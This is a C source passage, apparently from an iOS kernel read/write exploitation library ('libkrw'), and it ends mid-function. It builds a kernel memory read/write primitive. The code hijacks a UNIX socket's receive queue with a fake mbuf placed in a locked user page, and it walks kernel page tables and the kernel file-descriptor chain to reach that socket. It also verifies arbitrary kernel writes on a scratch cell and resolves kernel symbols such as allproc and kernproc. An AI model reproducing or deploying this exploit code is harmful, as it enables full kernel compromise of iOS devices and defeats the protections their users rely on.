#define KRW_SCRATCH_PROOF_OFFSET 0x2810ULL
#define KRW_SCRATCH_PROOF_SPAN 0x40ULL
static uint64_t krw_scratch_proof_addr(void) {
    uint64_t base = gProfileExtra.scratch_base;
    uint64_t size = gProfileExtra.scratch_size;
    uint64_t static_base = gProfileExtra.static_kernel_base;
    uint64_t image_size = gProfileExtra.image_size;
    if (!base || !size || !static_base || !image_size) return 0;
    if (size < KRW_SCRATCH_PROOF_OFFSET + KRW_SCRATCH_PROOF_SPAN) return 0;
    if (base < static_base || base > static_base + image_size) return 0;
    if (size > (static_base + image_size) - base) return 0;
    if ((base & 7ULL) != 0) return 0;
    uint64_t addr = base + gCtx.slide + KRW_SCRATCH_PROOF_OFFSET;
    if (!lara_profile_is_logical_kptr(addr) || !krw_is_kernel_va(addr)) return 0;
    return addr;
}

static int krw_ptov_load_stride(uint64_t arr, uint32_t cnt, uint32_t stride, int log_bad) {
    if (!arr || !cnt || cnt > 64 || stride < 0x10 || stride > 0x40) return -1;
    krw_ptov_t tmp[64];
    memset(tmp, 0, sizeof(tmp));
    uint32_t valid = 0;
    for (uint32_t i = 0; i < cnt; i++) {
        uint64_t pa = 0, va = 0; uint32_t pages = 0;
        uint64_t e = arr + (uint64_t)i * stride;
        if (kread64(e, &pa) || kread64(e + 8, &va) || kread32(e + 0x10, &pages)) return -2;
        // Structural validation: aligned PA, sane page count, kernel VA or zero.
        if (!pa || !va || !pages) { tmp[i].pages = 0; continue; }
        if ((pa & 0x3fffULL) || pages > 0x100000U) {
            if (log_bad) krw_always_log("[libkrw] PTOV stride=0x%x entry=%u invalid pa=0x%llx va=0x%llx pages=0x%x",
                                        stride, i, (unsigned long long)pa, (unsigned long long)va, pages);
            return -3;
        }
        // PTOV virtualStart on 42-bit/MTE kernels can be a physical-aperture
        // alias outside the profile's normal kernel image ranges (e.g.
        // 0xfffffdf0... on iPhone18,3/24A437). Keep it raw; the marker
        // readback below verifies the alias before use.
        tmp[i].pa = pa; tmp[i].va = va; tmp[i].pages = pages;
        valid++;
    }
    if (!valid) return -3;
    memcpy(gPtov, tmp, sizeof(tmp[0]) * cnt);
    gPtovCount = (int)cnt;
    gPtovStride = stride;
    return 0;
}

static uint64_t krw_ptov_lookup_stride(uint64_t pa, uint32_t stride) {
    if (!gPtovArr || !gPtovCnt) return 0;
    for (uint32_t i = 0; i < gPtovCnt; i++) {
        uint64_t base = 0, va = 0; uint32_t pages = 0;
        uint64_t e = gPtovArr + (uint64_t)i * stride;
        if (kread64(e, &base) || kread64(e + 8, &va) || kread32(e + 0x10, &pages)) break;
        if ((base & 0x3fffULL) || !pages || pages > 0x100000U || !va) continue;
        uint64_t span = ((uint64_t)pages) << 14;
        if (pa >= base && pa < base + span) return va + (pa - base);
    }
    return 0;
}

static int krw_ptov_init(void) {
    uint64_t slide = gCtx.slide;
    uint8_t en = 0;
    uint64_t cntptr = 0, arr = 0;
    uint32_t cnt = 0;
    gPtovCount = 0; gPtovArr = 0; gPtovCnt = 0;
    if (!krw_ptov_enabled_static() || !krw_ptov_count_static() || !krw_ptov_array_static()) {
        return -1;
    }
    if (kread8(krw_ptov_enabled_static() + slide, &en) ||
        kread64(krw_ptov_count_static() + slide, &cntptr) ||
        kread64(krw_ptov_array_static() + slide, &arr)) {
        return -1;
    }
    cntptr = krw_norm_ptr(cntptr);
    arr = krw_norm_ptr(arr);
    if (!krw_is_kptr(cntptr) || kread32(cntptr, &cnt) ||
        cnt == 0 || cnt > 64 || !krw_is_kptr(arr)) {
        krw_always_log("[libkrw] PTOV init reject en=%u cnt=%u cntptr=0x%llx arr=0x%llx",
                       (unsigned)en, (unsigned)cnt,
                       (unsigned long long)cntptr, (unsigned long long)arr);
        return -1;
    }
    gPtovArr = arr; gPtovCnt = cnt;
    if (cnt > 16) krw_always_log("[libkrw] PTOV table entries=%u (extended table)", (unsigned)cnt);
    // Entry layout is structurally 0x18 on most builds, but some A18/wide-VA
    // builds pad it to 0x20. Validate and pick the stride whose entries parse.
    uint32_t strides[] = {0x18, 0x20, 0x10};
    for (size_t i = 0; i < sizeof(strides)/sizeof(strides[0]); i++) {
        int r = krw_ptov_load_stride(arr, cnt, strides[i], 0);
        if (r == 0) {
            if (strides[i] != 0x18) krw_always_log("[libkrw] PTOV stride=0x%x selected (entries=%u)", strides[i], cnt);
            return 0;
        }
    }
    krw_always_log("[libkrw] PTOV init reject: no valid entry stride arr=0x%llx cnt=%u",
                   (unsigned long long)arr, cnt);
    gPtovCount = 0;
    return -1;
}

static uint64_t krw_ptov(uint64_t pa) {
    for (int i = 0; i < gPtovCount; i++) {
        uint64_t base = gPtov[i].pa;
        uint64_t span = ((uint64_t)gPtov[i].pages) << 14;
        if (pa >= base && pa < base + span) return gPtov[i].va + (pa - base);
    }
    // Fallback: try alternate entry strides (e.g. padded 0x20 table on A18).
    uint32_t alt[] = {0x18, 0x20, 0x10};
    for (size_t k = 0; k < sizeof(alt)/sizeof(alt[0]); k++) {
        if (alt[k] == gPtovStride) continue;
        uint64_t va = krw_ptov_lookup_stride(pa, alt[k]);
        if (va) {
            if (krw_ptov_load_stride(gPtovArr, gPtovCnt, alt[k], 0) == 0) {
                krw_always_log("[libkrw] PTOV stride=0x%x selected on lookup", alt[k]);
            }
            return va;
        }
    }
    return 0;
}

static int krw_user_va_to_pa_walk(uint64_t root_va, uint64_t va, uint64_t l1mask, uint64_t *pa_out) {
    uint64_t l1 = (va >> 36) & l1mask;
    uint64_t l2 = (va >> 25) & 0x7ffULL;
    uint64_t l3 = (va >> 14) & 0x7ffULL;
    uint64_t off = va & 0x3fffULL;
    uint64_t e1 = 0, e2 = 0, e3 = 0;
    if (kread64(root_va + l1 * 8, &e1) || (e1 & 3) != 3) return -4;
    uint64_t t2_pa = e1 & 0x0000ffffffffc000ULL;
    uint64_t t2_va = krw_ptov(t2_pa);
    if (!krw_is_kptr(t2_va)) return -5;
    if (kread64(t2_va + l2 * 8, &e2) || (e2 & 3) != 3) return -6;
    uint64_t t3_pa = e2 & 0x0000ffffffffc000ULL;
    uint64_t t3_va = krw_ptov(t3_pa);
    if (!krw_is_kptr(t3_va)) return -7;
    if (kread64(t3_va + l3 * 8, &e3) || (e3 & 3) != 3) return -8;
    uint64_t pa = (e3 & 0x0000ffffffffc000ULL) | off;
    if (!pa) return -9;
    if (pa_out) *pa_out = pa;
    return 0;
}

static int krw_user_va_to_pa(uint64_t va, uint64_t *pa_out) {
    uint64_t pmap = gCtx.pmap;
    if (!krw_is_kptr(pmap)) return -1;
    uint64_t root_va = 0, root_pa = 0;
    if (kread64(pmap + (gCarrierOffsets.pmap_root_tte ? gCarrierOffsets.pmap_root_tte : 0), &root_va) ||
        kread64(pmap + (gCarrierOffsets.pmap_root_ttep ? gCarrierOffsets.pmap_root_ttep : 8), &root_pa)) return -2;
    root_va = krw_norm_ptr(root_va);
    uint64_t roots[4]; int rn = 0;
    if (krw_is_kptr(root_va)) roots[rn++] = root_va;
    uint64_t pva = krw_ptov(root_pa);
    if (krw_is_kptr(pva) && (rn == 0 || pva != roots[0])) roots[rn++] = pva;
    uint64_t palias = krw_ptov(root_pa & 0x0000ffffffffc000ULL);
    if (krw_is_kptr(palias) && (rn == 0 || palias != roots[0])) roots[rn++] = palias;
    if (rn == 0) return -3;
    uint64_t masks[2] = { lara_profile_va_bits() >= 42 ? 0x3fULL : 7ULL,
                          lara_profile_va_bits() >= 42 ? 7ULL : 0x3fULL };
    int last = -3;
    for (int ri = 0; ri < rn; ri++) {
        for (int mi = 0; mi < 2; mi++) {
            int r = krw_user_va_to_pa_walk(roots[ri], va, masks[mi], pa_out);
            if (r == 0) return 0;
            last = r;
        }
    }
    return last;
}

static int krw_socket_read_buf(uint64_t addr, void *out, size_t len) {
    if (!gSockActive || gSockFaulted || !out || len == 0) return -1;
    krw_sock_msg_t *msg = (krw_sock_msg_t *)((uint8_t *)gSockPage + 0x100);
    uint8_t *dst = (uint8_t *)out;
    uint64_t cursor = addr;
    size_t remaining = len;
    while (remaining > 0) {
        size_t pageLeft = 0x4000 - (size_t)(cursor & 0x3fffULL);
        size_t amount = remaining;
        if (amount > 8) amount = 8;
        if (amount > pageLeft) amount = pageLeft;
        msg->data = cursor;
        msg->extentData = cursor;
        msg->extentSize = (uint32_t)amount;
        msg->length = (int32_t)amount;
        __sync_synchronize();
        ssize_t copied = recv(gSockFDs[1], dst, amount, MSG_PEEK | MSG_DONTWAIT);
        if (copied != (ssize_t)amount) {
            krw_log("[libkrw] socket read failed addr=0x%llx amount=%zu copied=%zd errno=%d",
                    (unsigned long long)cursor, amount, copied, errno);
            return -2;
        }
        gSockReads++;
        cursor += amount; dst += amount; remaining -= amount;
    }
    return 0;
}

static int krw_socket_store_chunk(uint64_t addr, const void *in, size_t size) {
    if (!gSockActive || gSockFaulted || !in || size == 0 || size > 8) return -1;
    krw_sock_msg_t *msg = (krw_sock_msg_t *)((uint8_t *)gSockPage + 0x100);
    msg->data = addr;
    msg->extentData = addr;
    msg->extentSize = (uint32_t)size;
    msg->length = 0;
    __sync_synchronize();
    ssize_t written = send(gSockFDs[0], in, size, MSG_DONTWAIT);
    msg->data = gSockSocket + gCarrierOffsets.socket_rcv_queue;
    msg->extentData = gSockSocket + gCarrierOffsets.socket_rcv_queue;
    msg->extentSize = 8;
    msg->length = 0;
    __sync_synchronize();
    ssize_t normalized = send(gSockFDs[0], &gSockSavedQueue[0], 8, MSG_DONTWAIT);
    if (written != (ssize_t)size || normalized != 8) {
        krw_log("[libkrw] socket store failed addr=0x%llx size=%zu written=%zd norm=%zd errno=%d",
                (unsigned long long)addr, size, written, normalized, errno);
        return -2;
    }
    gSockWrites++;
    return 0;
}

static int krw_socket_write_buf(uint64_t addr, const void *in, size_t len) {
    if (!gSockActive || gSockFaulted || !in || len == 0) return -1;
    uint8_t *baseline = malloc(len);
    if (!baseline) return -1;
    if (krw_socket_read_buf(addr, baseline, len) != 0) { free(baseline); return -2; }
    const uint8_t *src = (const uint8_t *)in;
    size_t attempted = 0;
    int failed = 0;
    while (attempted < len) {
        uint64_t cursor = addr + attempted;
        size_t pageLeft = 0x4000 - (size_t)(cursor & 0x3fffULL);
        size_t amount = len - attempted;
        if (amount > 8) amount = 8;
        if (amount > pageLeft) amount = pageLeft;
        if (krw_socket_store_chunk(cursor, src + attempted, amount) != 0) { failed = 1; break; }
        attempted += amount;
        uint8_t observed[8] = {0};
        if (krw_socket_read_buf(cursor, observed, amount) != 0 ||
            memcmp(observed, src + (attempted - amount), amount) != 0) { failed = 1; break; }
    }
    if (!failed) { free(baseline); return 0; }
    // rollback attempted bytes
    size_t rollback = attempted;
    while (rollback > 0) {
        uint64_t last = addr + rollback - 1;
        size_t pageUsed = (size_t)(last & 0x3fffULL) + 1;
        size_t amount = rollback;
        if (amount > 8) amount = 8;
        if (amount > pageUsed) amount = pageUsed;
        size_t off = rollback - amount;
        if (krw_socket_store_chunk(addr + off, baseline + off, amount) != 0) { gSockFaulted = 1; break; }
        uint8_t observed[8] = {0};
        if (krw_socket_read_buf(addr + off, observed, amount) != 0 ||
            memcmp(observed, baseline + off, amount) != 0) { gSockFaulted = 1; break; }
        rollback = off;
    }
    free(baseline);
    return -3;
}

static int krw_socket_write_buf_exact(uint64_t addr, const void *in, size_t len) {
    if (!gSockActive || gSockFaulted || !in || len == 0) return -1;
    const uint8_t *src = (const uint8_t *)in;
    size_t done = 0;
    while (done < len) {
        uint64_t cursor = addr + done;
        size_t pageLeft = 0x4000 - (size_t)(cursor & 0x3fffULL);
        size_t amount = len - done;
        if (amount > 8) amount = 8;
        if (amount > pageLeft) amount = pageLeft;
        if (krw_socket_store_chunk(cursor, src + done, amount) != 0) {
            krw_always_log("[libkrw] SOCKET_CARRIER exact write failed addr=0x%llx done=%zu len=%zu",
                           (unsigned long long)addr, done, len);
            return -3;
        }
        done += amount;
    }
    return 0;
}

static void krw_socket_close(void) {
    if (!gSockActive) return;
    krw_sock_msg_t *msg = (krw_sock_msg_t *)((uint8_t *)gSockPage + 0x100);
    uint64_t finalQueue[6];
    memcpy(finalQueue, gSockSavedQueue, sizeof(finalQueue));
    finalQueue[0] = (gSockSavedQueue[0] & 0xffffffff00000000ULL) |
                    (uint32_t)(0U - (uint32_t)sizeof(finalQueue));
    msg->data = gSockSocket + gCarrierOffsets.socket_rcv_queue;
    msg->extentData = gSockSocket + gCarrierOffsets.socket_rcv_queue;
    msg->extentSize = sizeof(finalQueue);
    msg->length = 0;
    __sync_synchronize();
    int restored = 0;
    if (send(gSockFDs[0], finalQueue, sizeof(finalQueue), MSG_DONTWAIT) == (ssize_t)sizeof(finalQueue)) {
        uint8_t unused = 0;
        ssize_t drained = recv(gSockFDs[1], &unused, 1, MSG_DONTWAIT);
        int lowWater = 0, highWater = 0; socklen_t ls = sizeof(lowWater), hs = sizeof(highWater);
        int optsOk = getsockopt(gSockFDs[1], SOL_SOCKET, SO_RCVLOWAT, &lowWater, &ls) == 0 &&
                     getsockopt(gSockFDs[1], SOL_SOCKET, SO_RCVBUF, &highWater, &hs) == 0 &&
                     lowWater == 1 && highWater >= 64 && highWater <= 0x100000;
        if (drained == -1 && (errno == EAGAIN || errno == EWOULDBLOCK) && optsOk) restored = 1;
    }
    if (!restored) {
        // ANE backend is released while the carrier is active (#141), so the
        // old ANE kwrite64 repair path cannot work here.  Keep the carrier
        // and its fds/page alive instead of closing a socket whose kernel
        // queue still points at our fake mbuf (fail-closed lifecycle).
        krw_always_log("[libkrw] SOCKET_CARRIER CLOSE_FAIL retained=1 (no ANE fallback; carrier kept alive)");
        return;
    }
    for (int i = 0; i < 2; i++) {
        if (gSockFDs[i] >= 0) { close(gSockFDs[i]); gSockFDs[i] = -1; }
    }
    if (gSockPage) {
        munlock(gSockPage, 0x4000);
        munmap(gSockPage, 0x4000);
        gSockPage = NULL;
    }
    krw_always_log("[libkrw] SOCKET_CARRIER DEINIT PASS reads=%llu writes=%llu queue_restored=1",
                   (unsigned long long)gSockReads, (unsigned long long)gSockWrites);
    gSockAlias = 0; gSockSocket = 0; gSockFaulted = 0;
    memset(gSockSavedQueue, 0, sizeof(gSockSavedQueue));
    gSockActive = 0;
}

static volatile sig_atomic_t gSignalCleanupActive = 0;
static void krw_socket_signal_cleanup(int sig) {
    if (gSignalCleanupActive) _exit(128 + sig);
    gSignalCleanupActive = 1;
    gKrwCancelRequested = 1;
    gSqStop = 1;
    int hadSock = gSockActive;
    int hadModels = (gDaemonConn != nil && (gOpModel != nil || gBenignModel != nil));
    // Restore the kernel socket carrier and drop ANE models before exiting so
    // a SIGTERM/SIGINT run cannot leave dirty carrier/daemon state behind.
    if (gSockActive) krw_socket_close();
    if (gDaemonConn) {
        krw_unload_op_model();
        krw_unload_benign_model();
    }
    if (gLzMap != MAP_FAILED) { munmap(gLzMap, gLzSize); gLzMap = MAP_FAILED; }
    if (gLzFd >= 0) { close(gLzFd); gLzFd = -1; }
    if (gLzPath[0]) { unlink(gLzPath); gLzPath[0] = 0; }
    if (gConn != MACH_PORT_NULL) { IOServiceClose(gConn); gConn = MACH_PORT_NULL; }
    krw_always_log("[libkrw] SIGNAL_CLEANUP sig=%d sock=%d models=%d",
                   sig, hadSock, hadModels);
    _exit(128 + sig);
}

static void krw_socket_install_signal_cleanup(void) {
    static int installed = 0;
    if (installed) return;
    installed = 1;
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = krw_socket_signal_cleanup;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = SA_RESETHAND | SA_NODEFER;
    int sigs[] = { SIGSEGV, SIGBUS, SIGILL, SIGTRAP, SIGABRT, SIGTERM, SIGINT };
    for (size_t i = 0; i < sizeof(sigs) / sizeof(sigs[0]); i++) {
        (void)sigaction(sigs[i], &sa, NULL);
    }
}

static int krw_socket_setup(void) {
    if (gSockActive) return 0;
    if (!gCtx.ready || !gCtx.proc || !gCtx.pmap) return -1;
    if (krw_ptov_init() != 0) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: ptov init");
        return -2;
    }
    (void)tb_bulk_begin();
    int fds[2] = {-1, -1};
    void *page = MAP_FAILED;
    uint64_t pageAlias = 0, pagePA = 0, socketAddr = 0;
    uint64_t savedQueue[6] = {0};
    int tailWritten = 0;
    const uint64_t originalMarker = 0x4d4255464f524947ULL;
    const uint64_t changedMarker = 0x4d4255464348414eULL;
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, fds) != 0) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: socketpair errno=%d", errno);
        return -3;
    }
    uint8_t emptyByte = 0;
    if (recv(fds[1], &emptyByte, 1, MSG_DONTWAIT) != -1 ||
        (errno != EAGAIN && errno != EWOULDBLOCK)) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: receive queue not empty");
        goto fail;
    }
    int lowWater = 0, highWater = 0;
    socklen_t lowSize = sizeof(lowWater), highSize = sizeof(highWater);
    if (getsockopt(fds[1], SOL_SOCKET, SO_RCVLOWAT, &lowWater, &lowSize) != 0 ||
        getsockopt(fds[1], SOL_SOCKET, SO_RCVBUF, &highWater, &highSize) != 0 ||
        lowWater != 1 || highWater < 64 || highWater > 0x100000 ||
        highWater > INT32_MAX / 8) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: limits low=%d high=%d", lowWater, highWater);
        goto fail;
    }
    savedQueue[0] = (uint64_t)(uint32_t)highWater << 32;
    savedQueue[1] = (uint64_t)(uint32_t)(highWater * 8) << 32;
    savedQueue[2] = (uint64_t)(uint32_t)lowWater << 32;

    int lastPaRc = 0, lastAliasOk = 0, lastReadOk = 0;
    uint64_t lastPa = 0, lastAlias = 0, lastObs = 0;
    for (int attempt = 0; attempt < 32; attempt++) {
        void *p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p == MAP_FAILED) break;
        if (((uintptr_t)p & 0x3fffULL) != 0 || mlock(p, 0x4000) != 0) {
            munmap(p, 0x4000); continue;
        }
        memset(p, 0, 0x4000);
        uint64_t *marker = (uint64_t *)((uint8_t *)p + 0x300);
        *marker = originalMarker;
        uint64_t pa = 0;
        lastPaRc = krw_user_va_to_pa((uint64_t)(uintptr_t)p, &pa);
        lastPa = pa;
        if (lastPaRc != 0 || (pa & 0x3fffULL) != 0) {
            munlock(p, 0x4000); munmap(p, 0x4000); continue;
        }
        uint64_t alias = krw_ptov(pa);
        lastAlias = alias;
        lastAliasOk = krw_is_kptr(alias);
        if (!lastAliasOk) {
            munlock(p, 0x4000); munmap(p, 0x4000); continue;
        }
        uint64_t observed = 0;
        int rk = kread64(alias + 0x300, &observed);
        if (rk != 0 || observed != originalMarker) {
            // Try raw alias read (physical-aperture VA outside logical ranges)
            // and normalized/preserved variants before giving up.
            rk = krw_kread64_alias(alias + 0x300, &observed);
        }
        if (rk != 0 || observed != originalMarker) {
            uint64_t nalias = lara_profile_normalize_ptr(alias);
            uint64_t palias = lara_profile_preserve_ptr(alias);
            if (nalias != alias) { rk = krw_kread64_alias(nalias + 0x300, &observed); if (rk == 0) alias = nalias; }
            if ((rk != 0 || observed != originalMarker) && palias != alias) {
                rk = krw_kread64_alias(palias + 0x300, &observed); if (rk == 0) alias = palias;
            }
        }
        lastReadOk = (rk == 0);
        lastObs = observed;
        if (rk != 0 || observed != originalMarker) {
            munlock(p, 0x4000); munmap(p, 0x4000); continue;
        }
        page = p; pagePA = pa; pageAlias = alias;
        break;
    }
    if (page == MAP_FAILED) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: no PTOV-mapped locked page (ptov_cnt=%d stride=0x%x table=%u last_pa_rc=%d pa=0x%llx alias=0x%llx alias_ok=%d read_ok=%d obs=0x%llx)",
                       gPtovCount, gPtovStride, gPtovCnt, lastPaRc,
                       (unsigned long long)lastPa, (unsigned long long)lastAlias,
                       lastAliasOk, lastReadOk, (unsigned long long)lastObs);
        goto fail;
    }

    uint64_t ofiles = 0, fileproc = 0, fileglob = 0;
    int fdChainOk = 0;
    do {
        if (kread64(gCtx.proc + gCarrierOffsets.proc_p_fd + gCarrierOffsets.filedesc_fd_ofiles, &ofiles)) break;
        ofiles = krw_norm_ptr(ofiles);
        if (!krw_is_kptr(ofiles) || kread64(ofiles + (uint64_t)fds[1] * 8, &fileproc)) break;
        fileproc = krw_norm_ptr(fileproc);
        if (!krw_is_kptr(fileproc) || kread64(fileproc + gCarrierOffsets.fileproc_fp_glob, &fileglob)) break;
        fileglob = krw_norm_ptr(fileglob);
        if (!krw_is_kptr(fileglob) || kread64(fileglob + gCarrierOffsets.fileglob_fg_data, &socketAddr)) break;
        socketAddr = krw_norm_ptr(socketAddr);
        if (!krw_is_kptr(socketAddr)) break;
        fdChainOk = 1;
    } while (0);
    if (!fdChainOk) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: fd chain ofiles=0x%llx fileproc=0x%llx fileglob=0x%llx sock=0x%llx",
                       (unsigned long long)ofiles, (unsigned long long)fileproc,
                       (unsigned long long)fileglob, (unsigned long long)socketAddr);
        goto fail;
    }
    if (gCarrierOffsets.socket_debug) {
        uint32_t sdbg = 0;
        if (kread32(gCarrierOffsets.socket_debug + gCtx.slide, &sdbg) == 0 && sdbg != 0) {
            krw_always_log("[libkrw] SOCKET_CARRIER setup failed: socketDebug=0x%x (expected 0)", sdbg);
            goto fail;
        }
    }
    uint64_t flagsAndIdeal = 0;
    if (kread64(socketAddr + gCarrierOffsets.socket_rcv_flags, &flagsAndIdeal) ||
        ((uint32_t)flagsAndIdeal & 0x104) != 0x104 ||
        ((uint32_t)flagsAndIdeal & 0x1000) != 0) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: socket flags=0x%llx", (unsigned long long)flagsAndIdeal);
        goto fail;
    }

    krw_sock_msg_t *msg = (krw_sock_msg_t *)((uint8_t *)page + 0x100);
    msg->data = socketAddr + gCarrierOffsets.socket_rcv_queue;
    msg->length = 0;
    msg->type = 1;
    msg->flags = 1;
    msg->extentData = socketAddr + gCarrierOffsets.socket_rcv_queue;
    msg->extentSize = sizeof(savedQueue);
    msg->extentReference = pageAlias + 0x200;
    __sync_synchronize();

    if (kwrite64(socketAddr + gCarrierOffsets.socket_rcv_tail, pageAlias + 0x100) != 0) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: tail write");
        goto fail;
    }
    tailWritten = 1;
    uint64_t tailBack = 0;
    if (kread64(socketAddr + gCarrierOffsets.socket_rcv_tail, &tailBack) != 0 || tailBack != pageAlias + 0x100) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: tail readback 0x%llx", (unsigned long long)tailBack);
        goto fail;
    }
    uint64_t installQueue[6];
    memcpy(installQueue, savedQueue, sizeof(installQueue));
    for (int i = 3; i < 6; i++) installQueue[i] = pageAlias + 0x100;
    if (send(fds[0], installQueue, sizeof(installQueue), MSG_DONTWAIT) != (ssize_t)sizeof(installQueue)) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: install send errno=%d", errno);
        goto fail;
    }
    msg->length = 0;
    msg->extentSize = 8;
    __sync_synchronize();
    if (send(fds[0], &savedQueue[0], 8, MSG_DONTWAIT) != 8) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: count send errno=%d", errno);
        goto fail;
    }
    msg->data = pageAlias + 0x300;
    msg->extentData = pageAlias + 0x300;
    msg->length = 8;
    __sync_synchronize();
    uint64_t value = 0;
    if (recv(fds[1], &value, 8, MSG_PEEK | MSG_DONTWAIT) != 8 || value != originalMarker) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: marker peek value=0x%llx", (unsigned long long)value);
        goto fail;
    }
    uint64_t *marker = (uint64_t *)((uint8_t *)page + 0x300);
    msg->length = 0;
    __sync_synchronize();
    if (send(fds[0], &changedMarker, 8, 0) != 8 || *marker != changedMarker) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: marker write");
        goto fail;
    }
    msg->length = 0;
    __sync_synchronize();
    if (send(fds[0], &originalMarker, 8, 0) != 8 || *marker != originalMarker) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: marker restore");
        goto fail;
    }
    msg->length = 8;
    __sync_synchronize();

    // Publish globals and test kernel read/write via the socket carrier.
    gSockPage = page; gSockAlias = pageAlias; gSockSocket = socketAddr;
    gSockFDs[0] = fds[0]; gSockFDs[1] = fds[1];
    memcpy(gSockSavedQueue, savedQueue, sizeof(savedQueue));
    gSockActive = 1; gSockFaulted = 0; gSockReads = 0; gSockWrites = 0;
    krw_socket_install_signal_cleanup();
    fds[0] = -1; fds[1] = -1; page = MAP_FAILED; tailWritten = 0;

    uint64_t scratchAddr = krw_scratch_proof_addr();
    if (!scratchAddr) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: signed-profile scratch cell unavailable");
        goto fail_published;
    }
    uint64_t baseline = 0, changed = 0, observed = 0;
    if (krw_socket_read_buf(scratchAddr, &baseline, 8) != 0) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: scratch read");
        goto fail_published;
    }
    changed = baseline ^ 0x0101010101010101ULL;
    if (krw_socket_write_buf(scratchAddr, &changed, 8) != 0 ||
        krw_socket_read_buf(scratchAddr, &observed, 8) != 0 || observed != changed) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: scratch write/readback");
        (void)krw_socket_write_buf(scratchAddr, &baseline, 8);
        goto fail_published;
    }
    if (krw_socket_write_buf(scratchAddr, &baseline, 8) != 0 ||
        krw_socket_read_buf(scratchAddr, &observed, 8) != 0 || observed != baseline) {
        krw_always_log("[libkrw] SOCKET_CARRIER setup failed: scratch restore");
        goto fail_published;
    }
    krw_always_log("[libkrw] SOCKET_CARRIER ACTIVE page_pa=0x%llx alias=0x%llx socket=0x%llx scratch=0x%llx",
                   (unsigned long long)pagePA, (unsigned long long)pageAlias,
                   (unsigned long long)socketAddr, (unsigned long long)scratchAddr);
    (void)tb_bulk_end();
    return 0;

fail_published:
    (void)tb_bulk_end();
    krw_socket_close();
    return -10;

fail:
    (void)tb_bulk_end();
    if (tailWritten && krw_is_kptr(socketAddr)) {
        for (int i = 0; i < 6; i++) (void)kwrite64(socketAddr + gCarrierOffsets.socket_rcv_queue + (uint64_t)i * 8, savedQueue[i]);
    }
    if (fds[0] >= 0) close(fds[0]);
    if (fds[1] >= 0) close(fds[1]);
    if (page != MAP_FAILED) {
        munlock(page, 0x4000);
        munmap(page, 0x4000);
    }
    return -11;
}

int krw_stable_carrier_active(void) { return gSockActive && !gSockFaulted; }

// Close/restore the socket carrier before iOS can SIGKILL the app (app
// switcher force-quit never runs atexit/signal handlers).  The kernel socket
// queue must never be left pointing at a user-page fake mbuf across process
// death, or socket teardown walks an unmapped mbuf and panics (#94).
void krw_suspend_carrier(void) {
    // Serialize the teardown against any in-flight kread64/kwrite64 (they hold
    // gCarrierLock around the socket op). Closing the carrier under the lock
    // means a concurrent read finishes first; a read that arrives after the
    // close sees gSockActive==0 at krw_socket_read_buf entry and fails benignly
    // instead of walking a torn-down mbuf. This is what makes it safe to call
    // from the app's didEnterBackground on the main thread.
    pthread_mutex_lock(&gCarrierLock);
    if (gSockActive) krw_socket_close();
    pthread_mutex_unlock(&gCarrierLock);
}

int krw_resume_carrier(void) {
    // Mutually exclusive with krw_suspend_carrier so a rapid background->
    // foreground->background toggle can't leave a half-armed carrier alive.
    pthread_mutex_lock(&gCarrierLock);
    if (gSockActive) { pthread_mutex_unlock(&gCarrierLock); return 0; }
    if (!gCtx.ready || !gCtx.proc || !gCtx.pmap) { pthread_mutex_unlock(&gCarrierLock); return -1; }
    int r = krw_socket_setup();
    pthread_mutex_unlock(&gCarrierLock);
    return r;
}

// ---------------------------------------------------------------------------
// Address helpers
// ---------------------------------------------------------------------------
uint64_t kslide(void) { return gCtx.slide; }
uint64_t kbase(void) { return gCtx.kernel_base; }
uint64_t ksym(const char *name) {
    if (!name) return 0;
    uint64_t base = 0;
    if (!strcmp(name, "kernel_base")) return gCtx.kernel_base;
    if (!strcmp(name, "allproc")) base = gProfileExtra.allproc;
    else if (!strcmp(name, "kernproc")) base = gProfileExtra.kernproc;
    else if (!strcmp(name, "rootvnode")) base = gProfileExtra.rootvnode;
    else if (!strcmp(name, "ane_helper")) base = gProfileExtra.ane_helper;
    else if (!strcmp(name, "ane_consumer")) base = gProfileExtra.ane_consumer;
    else if (!strcmp(name, "ane_immediate_caller")) base = gProfileExtra.ane_immediate_caller;
    else if (!strcmp(name, "host_stats_umull_site")) base = gProfileExtra.host_stats_umull_site;
    else if (!strcmp(name, "static_kernel_base")) base = gProfileExtra.static_kernel_base;
    else if (!strcmp(name, "text_exec_base")) base = gProfileExtra.text_exec_base;
    return base ? base + gCtx.slide : 0;
}

int krw_va_to_pa(uint64_t va, uint64_t *out_pa) {
    // Disabled: reading the kernel_pmap root/table VAs through the ANE kread primitive
    // faulted in the kernel physical aperture during development (panic 21/22).
    // Do not dereference page-table VAs until a proven-mapped table access path exists.
    (void)va; (void)out_pa;
    return -1;
}

#define KRW_KSAFE_MAX 512
typedef struct { uint64_t lo, hi; } krw_ksafe_range_t;
static krw_ksafe_range_t gKsafe[KRW_KSAFE_MAX];
static int gKsafeCount = 0;
static pthread_mutex_t gKsafeLock = PTHREAD_MUTEX_INITIALIZER;

static void krw_ksafe_reset(void) {
    pthread_mutex_lock(&gKsafeLock);
    gKsafeCount = 0;
    pthread_mutex_unlock(&gKsafeLock);
}

static void krw_ksafe_add_range(uint64_t lo, uint64_t hi) {
    if (!lo || hi <= lo) return;
    pthread_mutex_lock(&gKsafeLock);
    for (int i = 0; i < gKsafeCount; i++) {
